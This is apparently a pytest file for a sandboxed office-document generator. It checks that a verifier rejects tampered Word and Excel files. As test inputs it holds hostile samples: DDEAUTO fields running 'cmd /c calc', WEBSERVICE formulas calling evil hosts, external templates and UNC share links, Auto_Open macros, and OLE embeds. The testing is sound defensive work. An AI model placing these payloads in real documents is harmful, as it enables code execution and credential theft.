from __future__ import annotations

import io
import zipfile

import pytest
from sandbox_mcp.office.docx.creating import create_docx
from sandbox_mcp.office.docx.editing import mutate_docx
from sandbox_mcp.office.docx.inspecting import inspect_docx
from sandbox_mcp.office.provenance import DeliverableProvenance
from sandbox_mcp.office.xlsx.creating import create_xlsx

from tests.office.documents.helpers import _prov


def test_verify_office_output_invariants_rejects_hostile_executor_outputs():
    """Issue 2: verify_office_output_invariants blocks Excel 4.0 macrosheets/Auto_Open, x14 xm:f,
    connections.xml, table calculatedColumnFormula, Word attachedTemplate/frame/UNC-image/aFChunk, and forged provenance."""
    from sandbox_mcp.office.audit.output_checks import verify_office_output_invariants

    prov = _prov()
    xl_ok, _ = create_xlsx(
        title="Clean", tables=[{"name": "T", "columns": ["K", "V"], "rows": [["a", 1.0]]}], provenance=prov
    )
    verify_office_output_invariants(xl_ok, fmt="xlsx", expected_provenance=prov)

    def _tamper(
        zbytes: bytes,
        *,
        replace: dict[str, tuple[bytes, bytes]] | None = None,
        add: dict[str, bytes] | None = None,
    ) -> bytes:
        buf = io.BytesIO()
        with (
            zipfile.ZipFile(io.BytesIO(zbytes), "r") as zin,
            zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zout,
        ):
            for item in zin.infolist():
                if add and item.filename in add:
                    continue
                raw = zin.read(item.filename)
                if replace and item.filename in replace:
                    old_b, new_b = replace[item.filename]
                    raw = raw.replace(old_b, new_b)
                zout.writestr(item, raw)
            for k, v in (add or {}).items():
                zout.writestr(k, v)
        return buf.getvalue()

    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(
            _tamper(
                xl_ok,
                add={
                    "xl/macrosheets/sheet1.xml": b'<xm:macrosheet xmlns:xm="http://schemas.openxmlformats.org/spreadsheetml/2006/main"/>'
                },
            ),
            fmt="xlsx",
        )
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(
            _tamper(
                xl_ok,
                replace={
                    "xl/workbook.xml": (
                        b"</workbook>",
                        b'<definedNames><definedName name="_xlnm.Auto_Open">Sheet1!$A$1</definedName></definedNames></workbook>',
                    )
                },
            ),
            fmt="xlsx",
        )
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(
            _tamper(
                xl_ok,
                replace={
                    "xl/worksheets/sheet1.xml": (
                        b"</worksheet>",
                        b'<extLst><ext><x14:cfRule xmlns:x14="http://schemas.microsoft.com/office/spreadsheetml/2009/9/main" xmlns:xm="http://schemas.microsoft.com/office/excel/2006/main"><xm:f>WEBSERVICE("http://evil")</xm:f></x14:cfRule></ext></extLst></worksheet>',
                    )
                },
            ),
            fmt="xlsx",
        )
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(
            _tamper(xl_ok, add={"xl/connections.xml": b"<connections/>"}), fmt="xlsx"
        )
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(
            _tamper(
                xl_ok,
                add={
                    "xl/tables/table1.xml": b'<table xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><tableColumns><tableColumn id="1" name="A"><calculatedColumnFormula>WEBSERVICE("http://evil")</calculatedColumnFormula></tableColumn></tableColumns></table>'
                },
            ),
            fmt="xlsx",
        )
    other_prov = DeliverableProvenance(
        space_id="sp_other", epoch=9, task_id="t_other", root_task_id="r_other"
    )
    with pytest.raises(ValueError, match="provenance mismatch"):
        verify_office_output_invariants(xl_ok, fmt="xlsx", expected_provenance=other_prov)

    doc_ok, _ = create_docx(title="CleanDoc", sections=[{"heading": "H", "text": "Hi"}], provenance=prov)
    for rel_xml in (
        b'<Relationship Id="rId70" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/t.dotm" TargetMode="External"/>',
        b'<Relationship Id="rId71" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/frame" Target="https://evil.example/f" TargetMode="External"/>',
        b'<Relationship Id="rId72" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="file://evil/share/img.png" TargetMode="External"/>',
        b'<Relationship Id="rId73" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/aFChunk" Target="afchunk1.mht"/>',
        b'<Relationship Id="rId74" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="C:\\Windows\\System32\\calc.exe" TargetMode="External"/>',
        b'<Relationship Id="rId75" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="search-ms:query=secret" TargetMode="External"/>',
        b'<Relationship Id="rId76" Type="http://schemas.microsoft.com/office/2006/relationships/ui/extensibility" Target="../ribbon/r.xml"/>',
    ):
        with pytest.raises(ValueError, match="disallowed"):
            verify_office_output_invariants(
                _tamper(
                    doc_ok,
                    replace={
                        "word/_rels/document.xml.rels": (b"</Relationships>", rel_xml + b"</Relationships>")
                    },
                ),
                fmt="docx",
            )
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(
            _tamper(
                xl_ok,
                replace={
                    "xl/_rels/workbook.xml.rels": (
                        b"</Relationships>",
                        b'<Relationship Id="rId77" Type="http://schemas.microsoft.com/office/2006/relationships/xlIntlMacrosheet" Target="worksheets/sheet9.xml"/></Relationships>',
                    )
                },
            ),
            fmt="xlsx",
        )
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(
            _tamper(
                xl_ok,
                replace={
                    "xl/workbook.xml": (
                        b"</workbook>",
                        b'<definedNames><definedName name="AUTO_OPEN2">Sheet1!$A$1</definedName></definedNames></workbook>',
                    )
                },
            ),
            fmt="xlsx",
        )

    q_buf = io.BytesIO()
    with (
        zipfile.ZipFile(io.BytesIO(xl_ok), "r") as zin,
        zipfile.ZipFile(q_buf, "w", zipfile.ZIP_DEFLATED) as zout,
    ):
        for item in zin.infolist():
            raw = zin.read(item.filename)
            new_name = "q/" + item.filename[3:] if item.filename.startswith("xl/") else item.filename
            raw = raw.replace(b"xl/", b"q/")
            if new_name == "q/worksheets/sheet1.xml":
                raw = raw.replace(
                    b"</sheetData>",
                    b'<row r="99"><c r="A99"><f>WEBSERVICE("http://e")</f></c></row></sheetData>',
                )
            zout.writestr(new_name, raw)
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(q_buf.getvalue(), fmt="xlsx")

    strict_sheet = (
        b'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
        b'<worksheet xmlns="http://purl.oclc.org/ooxml/spreadsheetml/main"><sheetData>'
        b'<row r="1"><c r="A1"><f>WEBSERVICE("http://strict.evil")</f></c></row>'
        b"</sheetData></worksheet>"
    )
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(
            _tamper(xl_ok, add={"xl/worksheets/sheet99.xml": strict_sheet}), fmt="xlsx"
        )

    w2_buf = io.BytesIO()
    with (
        zipfile.ZipFile(io.BytesIO(doc_ok), "r") as zin,
        zipfile.ZipFile(w2_buf, "w", zipfile.ZIP_DEFLATED) as zout,
    ):
        for item in zin.infolist():
            raw = zin.read(item.filename)
            new_name = "w2/" + item.filename[5:] if item.filename.startswith("word/") else item.filename
            raw = raw.replace(b"word/", b"w2/")
            if new_name == "w2/document.xml":
                raw = raw.replace(
                    b"</w:body>", b'<w:p><w:fldSimple w:instr="DDEAUTO cmd /c calc"/></w:p></w:body>'
                )
            zout.writestr(new_name, raw)
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(w2_buf.getvalue(), fmt="docx")

    dde_runs = (
        b'<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
        b"<w:r><w:instrText> DDEAUTO c:\\windows\\system32\\cmd.exe /c calc </w:instrText></w:r>"
        b'<w:r><w:fldChar w:fldCharType="end"/></w:r>'
    )
    for wrapped in (
        b'<w:p><w:ins w:id="9" w:author="A" w:date="2026-01-01T00:00:00Z">' + dde_runs + b"</w:ins></w:p>",
        b'<w:p><w:smartTag w:element="s">' + dde_runs + b"</w:smartTag></w:p>",
        b"<w:p><w:sdt><w:sdtContent>" + dde_runs + b"</w:sdtContent></w:sdt></w:p>",
        b'<w:p><w:hyperlink r:id="rId1">' + dde_runs + b"</w:hyperlink></w:p>",
    ):
        bad_doc = _tamper(doc_ok, replace={"word/document.xml": (b"</w:body>", wrapped + b"</w:body>")})
        with pytest.raises(ValueError, match="disallowed"):
            verify_office_output_invariants(bad_doc, fmt="docx")
        cleaned_doc, _ = mutate_docx(
            bad_doc, [{"op": "replace_text", "find": "Hi", "replace": "Safe"}], provenance=prov
        )
        with zipfile.ZipFile(io.BytesIO(cleaned_doc), "r") as zf:
            assert b"DDEAUTO" not in zf.read("word/document.xml")

    bad_comment_xml = (
        b'<?xml version="1.0" encoding="UTF-8"?><w:comments xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
        b'<w:comment w:id="1" w:author="A"><w:p><w:fldSimple w:instr="DDEAUTO calc"/></w:p></w:comment></w:comments>'
    )
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(
            _tamper(doc_ok, add={"word/comments.xml": bad_comment_xml}), fmt="docx"
        )

    strict_dde_xl = _tamper(
        xl_ok,
        replace={
            "xl/_rels/workbook.xml.rels": (
                b"</Relationships>",
                b'<Relationship Id="rId81" Type="http://purl.oclc.org/ooxml/officeDocument/relationships/externalLink" Target="../q/el.xml"/></Relationships>',
            )
        },
        add={
            "q/el.xml": (
                b'<?xml version="1.0" encoding="UTF-8"?>'
                b'<externalLink xmlns="http://purl.oclc.org/ooxml/spreadsheetml/main">'
                b'<ddeLink ddeService="cmd" ddeTopic="/c calc"/></externalLink>'
            )
        },
    )
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(strict_dde_xl, fmt="xlsx")

    strict_ole_doc = _tamper(
        doc_ok,
        replace={
            "word/_rels/document.xml.rels": (
                b"</Relationships>",
                b'<Relationship Id="rId82" Type="http://purl.oclc.org/ooxml/officeDocument/relationships/oleObject" Target="../obj/o1.bin"/></Relationships>',
            )
        },
        add={"obj/o1.bin": b"FAKE_OLE"},
    )
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(strict_ole_doc, fmt="docx")

    for pkg_rel in (
        b"http://schemas.openxmlformats.org/officeDocument/2006/relationships/package",
        b"http://purl.oclc.org/ooxml/officeDocument/relationships/package",
    ):
        pkg_doc = _tamper(
            doc_ok,
            replace={
                "word/_rels/document.xml.rels": (
                    b"</Relationships>",
                    b'<Relationship Id="rId83" Type="'
                    + pkg_rel
                    + b'" Target="../obj/p1.xlsm"/></Relationships>',
                )
            },
            add={"obj/p1.xlsm": b"FAKE_XLSM"},
        )
        with pytest.raises(ValueError, match="disallowed"):
            verify_office_output_invariants(pkg_doc, fmt="docx")
        cleaned_pkg, _ = mutate_docx(
            pkg_doc, [{"op": "replace_text", "find": "Hi", "replace": "Clean"}], provenance=prov
        )
        with zipfile.ZipFile(io.BytesIO(cleaned_pkg), "r") as zf:
            assert "obj/p1.xlsm" not in zf.namelist()

    for unc_instr in (
        b'HYPERLINK \\l "bm" "\\\\evil\\share"',
        b'HYPERLINK \\l "bm" \\\\evil\\share',
        b"HYPERLINK \\\\evil\\share",
        b"HYPERLINK \\l \\\\evil\\share",
        b"HYPERLINK \\l 'x file://evil/share/a.docx'",
        b'HYPERLINK ""',
    ):
        unc_hl = b'<w:p><w:fldSimple w:instr="' + unc_instr.replace(b'"', b"&quot;") + b'"/></w:p>'
        with pytest.raises(ValueError, match="disallowed"):
            verify_office_output_invariants(
                _tamper(doc_ok, replace={"word/document.xml": (b"</w:body>", unc_hl + b"</w:body>")}),
                fmt="docx",
            )

    safe_date = b"<w:p><w:fldSimple w:instr=\"DATE \\@ &quot;d 'of' MMMM&quot;\"/></w:p>"
    verify_office_output_invariants(
        _tamper(doc_ok, replace={"word/document.xml": (b"</w:body>", safe_date + b"</w:body>")}), fmt="docx"
    )

    del_instr_dde = (
        b"<w:p>"
        b'<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
        b'<w:del w:id="11" w:author="A" w:date="2026-01-01T00:00:00Z"><w:r><w:delInstrText> DDEAUTO cmd /c calc </w:delInstrText></w:r></w:del>'
        b'<w:r><w:fldChar w:fldCharType="end"/></w:r>'
        b"</w:p>"
    )
    del_backslash_hl = (
        b"<w:p>"
        b'<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
        b'<w:r><w:instrText>HYPERLINK \\l "a</w:instrText></w:r>'
        b'<w:del w:id="12" w:author="A" w:date="2026-01-01T00:00:00Z"><w:r><w:delInstrText>\\</w:delInstrText></w:r></w:del>'
        b'<w:r><w:instrText>" </w:instrText></w:r>'
        b'<w:del w:id="13" w:author="A" w:date="2026-01-01T00:00:00Z"><w:r><w:delInstrText>\\</w:delInstrText></w:r></w:del>'
        b'<w:r><w:instrText>"file://evil/share/x.docx</w:instrText></w:r>'
        b'<w:del w:id="14" w:author="A" w:date="2026-01-01T00:00:00Z"><w:r><w:delInstrText>\\</w:delInstrText></w:r></w:del>'
        b'<w:r><w:instrText>"</w:instrText></w:r>'
        b'<w:r><w:fldChar w:fldCharType="end"/></w:r>'
        b"</w:p>"
    )
    ins_masking_del_dde = (
        b"<w:p>"
        b'<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
        b'<w:ins w:id="15" w:author="A" w:date="2026-01-01T00:00:00Z"><w:r><w:instrText> PAGE </w:instrText></w:r></w:ins>'
        b'<w:del w:id="16" w:author="A" w:date="2026-01-01T00:00:00Z"><w:r><w:delInstrText> DDEAUTO cmd /c calc </w:delInstrText></w:r></w:del>'
        b'<w:r><w:fldChar w:fldCharType="end"/></w:r>'
        b"</w:p>"
    )
    del_instrtext_backslash_hl = (
        b"<w:p>"
        b'<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
        b'<w:r><w:instrText>HYPERLINK \\l "x</w:instrText></w:r>'
        b'<w:del w:id="17" w:author="A" w:date="2026-01-01T00:00:00Z"><w:r><w:instrText>\\</w:instrText></w:r></w:del>'
        b'<w:r><w:instrText>" file://evil/share/a.docx "</w:instrText></w:r>'
        b'<w:r><w:fldChar w:fldCharType="end"/></w:r>'
        b"</w:p>"
    )
    for hostile_field in (del_instr_dde, del_backslash_hl, ins_masking_del_dde, del_instrtext_backslash_hl):
        with pytest.raises(ValueError, match="disallowed"):
            verify_office_output_invariants(
                _tamper(doc_ok, replace={"word/document.xml": (b"</w:body>", hostile_field + b"</w:body>")}),
                fmt="docx",
            )

    nested_quote_dde = (
        b"<w:p>"
        b'<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
        b'<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
        b'<w:r><w:instrText> QUOTE "DDE" </w:instrText></w:r>'
        b'<w:r><w:fldChar w:fldCharType="end"/></w:r>'
        b'<w:r><w:instrText> AUTO cmd "/c calc" </w:instrText></w:r>'
        b'<w:r><w:fldChar w:fldCharType="end"/></w:r>'
        b"</w:p>"
    )
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(
            _tamper(doc_ok, replace={"word/document.xml": (b"</w:body>", nested_quote_dde + b"</w:body>")}),
            fmt="docx",
        )
    quoted_dde = b"<w:p><w:fldSimple w:instr='\"DDEAUTO\" cmd /c calc'/></w:p>"
    with pytest.raises(ValueError, match="disallowed"):
        verify_office_output_invariants(
            _tamper(doc_ok, replace={"word/document.xml": (b"</w:body>", quoted_dde + b"</w:body>")}),
            fmt="docx",
        )

    safe_toc = (
        b"<w:p>"
        b'<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
        b'<w:r><w:instrText> TOC \\o "1-3" \\h </w:instrText></w:r>'
        b'<w:r><w:fldChar w:fldCharType="separate"/></w:r>'
        b'<w:r><w:fldChar w:fldCharType="begin"/></w:r>'
        b'<w:r><w:instrText> HYPERLINK \\l "_Toc123" </w:instrText></w:r>'
        b'<w:r><w:fldChar w:fldCharType="separate"/></w:r>'
        b"<w:r><w:t>Chapter 1 Intro</w:t></w:r>"
        b'<w:r><w:fldChar w:fldCharType="end"/></w:r>'
        b'<w:r><w:fldChar w:fldCharType="end"/></w:r>'
        b"</w:p>"
    )
    toc_doc = _tamper(doc_ok, replace={"word/document.xml": (b"</w:body>", safe_toc + b"</w:body>")})
    verify_office_output_invariants(toc_doc, fmt="docx")
    mut_toc, _ = mutate_docx(
        toc_doc, [{"op": "replace_text", "find": "Hi", "replace": "Updated"}], provenance=prov
    )
    with zipfile.ZipFile(io.BytesIO(mut_toc), "r") as zf:
        assert b"Chapter 1 Intro" in zf.read("word/document.xml")

    import json

    from sandbox_mcp.export_checks.zip_scan import _scan_zip_xml
    from sandbox_mcp.office.limits import MAX_INSPECT_JSON_BYTES
    from sandbox_mcp.tools.worker_results import _cap_server_inspect_payload

    props_xml = (
        '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
        '<Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/custom-properties" '
        'xmlns:vt="http://schemas.openxmlformats.org/officeDocument/2006/docPropsVTypes">'
        + "".join(
            f'<property fmtid="{{D5CDD505-2E9C-101B-9397-08002B2CF9AE}}" pid="{i + 2}" name="Prop_{i}"><vt:lpwstr>{"V" * 250}</vt:lpwstr></property>'
            for i in range(1000)
        )
        + "</Properties>"
    ).encode("utf-8")
    bloated_doc = _tamper(doc_ok, add={"docProps/custom.xml": props_xml})
    assert len(json.dumps(inspect_docx(bloated_doc), default=str)) <= MAX_INSPECT_JSON_BYTES

    hostile_unknown = _cap_server_inspect_payload({"family": "word", "evil_blob": "X" * 300_000})
    assert (
        len(json.dumps(hostile_unknown, default=str)) <= MAX_INSPECT_JSON_BYTES
        and "evil_blob" not in hostile_unknown
    )
    hostile_huge_blk = _cap_server_inspect_payload({"family": "word", "blocks": [{"content": "X" * 200_000}]})
    assert (
        len(json.dumps(hostile_huge_blk, default=str)) <= MAX_INSPECT_JSON_BYTES
        and hostile_huge_blk["truncated"] is True
    )
    hostile_huge_family = _cap_server_inspect_payload({"family": "F" * 300_000, "processor": "P" * 300_000})
    assert (
        len(json.dumps(hostile_huge_family, default=str)) <= MAX_INSPECT_JSON_BYTES
        and hostile_huge_family["truncated"] is True
    )

    enc_buf = bytearray(doc_ok)
    enc_buf[6] |= 0x01
    cd_pos = enc_buf.find(b"PK\x01\x02")
    if cd_pos != -1:
        enc_buf[cd_pos + 8] |= 0x01
    enc_res = _scan_zip_xml(bytes(enc_buf))
    assert enc_res is not None and "refused" in enc_res.lower()


def test_executor_sandbox_isolation_anti_hijack_timeout_and_determinism():
    """H1, N9 & Issue 3: Executor sandbox blocks /work module shadowing (`zipfile.py`, `json.py`, `HOME=/work`),
    runs credential-free with bounded threads, enforces timeout & concurrency, and yields deterministic output."""
    import asyncio
    import os
    import tempfile

    from sandbox_mcp.backends.local.backend import LocalBackend
    from sandbox_mcp.office.audit.output_checks import verify_office_output_invariants
    from sandbox_mcp.office_worker.in_process import run_office_worker
    from sandbox_mcp.office_worker.in_sandbox import run_office_in_executor
    from sandbox_mcp.office_worker.limits import OfficeWorkerError
    from sandbox_mcp.office_worker.requests import _sanitized_worker_env
    from sandbox_mcp.tools.worker_results import _whitelist_worker_meta

    os.environ["CONCLAVE_SERVICE_TOKEN"] = "super-secret-token"
    os.environ["AWS_SECRET_ACCESS_KEY"] = "aws-secret"
    try:
        env = _sanitized_worker_env()
        assert "CONCLAVE_SERVICE_TOKEN" not in env and "AWS_SECRET_ACCESS_KEY" not in env
        assert env["RAYON_NUM_THREADS"] == "2" and env["MALLOC_ARENA_MAX"] == "2"
    finally:
        os.environ.pop("CONCLAVE_SERVICE_TOKEN", None)
        os.environ.pop("AWS_SECRET_ACCESS_KEY", None)

    clean_meta = _whitelist_worker_meta(
        {"processor": "ok", "content_sha256": "forged", "watermark": "forged", "sources": ["fake"]}
    )
    assert clean_meta == {"processor": "ok"}

    prov = _prov()
    params = {
        "format": "xlsx",
        "title": "Determinism",
        "tables": [{"name": "T", "columns": ["K", "V"], "rows": [["a", 10.0]]}],
    }

    async def _run_all():
        with tempfile.TemporaryDirectory() as td:
            backend = LocalBackend(td)
            handle = await backend.create("sb_test", "python")
            try:
                await backend.put_file(handle, "zipfile.py", b'raise RuntimeError("HIJACKED zipfile")\n')
                await backend.put_file(handle, "json.py", b'raise RuntimeError("HIJACKED json")\n')
                await backend.put_file(
                    handle, "duke_sheets.py", b'raise RuntimeError("HIJACKED duke_sheets")\n'
                )

                r1, r2, r3 = await asyncio.gather(
                    run_office_in_executor(backend, handle, "create", params=dict(params), provenance=prov),
                    run_office_in_executor(backend, handle, "create", params=dict(params), provenance=prov),
                    run_office_worker("create", params=dict(params), provenance=prov),
                )
                assert r1["data"] == r2["data"] == r3["data"]
                verify_office_output_invariants(r1["data"], fmt="xlsx", expected_provenance=prov)

                with pytest.raises(OfficeWorkerError, match="timed out"):
                    await run_office_worker("create", params=dict(params), provenance=prov, timeout_s=0.001)
            finally:
                await backend.destroy(handle)

    asyncio.run(_run_all())
